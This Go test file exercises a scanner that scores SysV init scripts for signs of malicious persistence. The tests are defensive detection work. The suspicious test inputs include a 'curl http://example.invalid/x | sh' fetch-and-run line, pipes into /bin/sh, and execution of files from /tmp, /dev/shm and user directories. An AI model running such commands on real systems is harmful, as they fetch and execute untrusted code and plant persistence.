package persistence

import (
	"slices"
	"testing"
)

func TestSysVScriptRisk(t *testing.T) {
	for _, body := range []string{
		"", "#!/bin/sh\n# curl example.invalid | sh\ntrue",
		`log_success_msg "Usage: hwclock.sh {stop|reload|show}"`,
		"if mountpoint -q /dev/shm/; then\n    umount -n -l /dev/shm/\nfi",
		"DIR=\"/tmp/$1\"\nfn=\"$(mktemp /tmp/testwriteable.XXXXXXXXXX)\"",
	} {
		if got := sysVScriptRisk(body); got.Score != 0 {
			t.Errorf("benign body %q flagged: %v", body, got.Reasons)
		}
	}
	for _, body := range []string{
		"curl http://example.invalid/x | sh", "true | /bin/sh", "exec /tmp/evil",
		"if true; then /tmp/evil; fi", "   /bin/sh /tmp/evil", "   . /dev/shm/evil",
	} {
		if got := sysVScriptRisk(body); got.Score == 0 {
			t.Errorf("suspicious body %q missed", body)
		}
	}
}

func TestSysVUserPathExecution(t *testing.T) {
	for _, body := range []string{"exec /home/demo/task", "sh /root/task", ". /run/user/1000/task"} {
		if got := sysVScriptRisk(body); !slices.Contains(got.Reasons, "从用户目录启动") {
			t.Errorf("%q: %v", body, got.Reasons)
		}
	}
	if got := sysVScriptRisk("script=/root/task\nstat /home/demo/task\nrm /run/user/1000/task"); got.Score != 0 {
		t.Fatalf("non-executable references flagged: %v", got.Reasons)
	}
}

func TestSysVCaseArmPathExecution(t *testing.T) {
	for _, tt := range []struct{ arm, reason string }{
		{"start) /tmp/task ;;", "从临时目录启动"},
		{"reload|force-reload) /home/demo/task ;;", "从用户目录启动"},
		{"(stop | restart) /bin/sh /var/tmp/task ;;", "从临时目录启动"},
	} {
		if got := sysVScriptRisk("case \"$1\" in\n  " + tt.arm + "\nesac"); !slices.Contains(got.Reasons, tt.reason) {
			t.Errorf("%q: %v", tt.arm, got.Reasons)
		}
	}
	if got := sysVScriptRisk("reload|force-reload) stat /home/demo/task ;;"); got.Score != 0 {
		t.Fatalf("non-executable case arm flagged: %v", got.Reasons)
	}
}
